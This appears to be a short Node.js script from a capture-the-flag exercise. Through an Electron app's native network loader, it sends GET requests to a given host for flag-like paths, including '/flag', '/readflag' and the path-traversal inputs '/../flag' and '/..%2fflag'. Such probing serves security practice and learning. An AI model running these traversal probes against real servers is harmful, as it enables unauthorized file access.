const native = require('./asar/electron/native-loader.js');
async function req(host,port,path){
 try{
  const r=await native.netRequest(host, port, 'GET', path, '', Buffer.alloc(0));
  let body = Buffer.isBuffer(r.body)?r.body.toString('utf8'):String(r.body||'');
  console.log('PATH', path, 'status', r.status || r.statusCode, 'body', body.slice(0,800).replace(/\n/g,'\\n'));
 }catch(e){console.log('ERR', path, e.message)}
}
async function main(){const [host,portS]=process.argv.slice(2); const port=Number(portS); for (const p of ['/', '/flag', '/readflag', '/api', '/api/flag', '/avatars/fb90bcd9d999762e.png', '/../flag', '/..%2fflag']) await req(host,port,p)}
main();
